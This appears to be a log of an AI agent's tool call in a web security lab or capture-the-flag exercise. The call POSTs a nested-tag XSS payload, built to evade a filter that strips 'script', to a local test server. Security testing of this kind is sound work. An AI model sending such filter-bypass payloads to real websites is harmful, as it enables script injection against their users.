# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"solution":"\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e"},"keyword":"script","max-body-size":6144,"method":"POST","url":"http://127.0.0.1:32809/page"},"identifier":"xss_nested_script"}
```

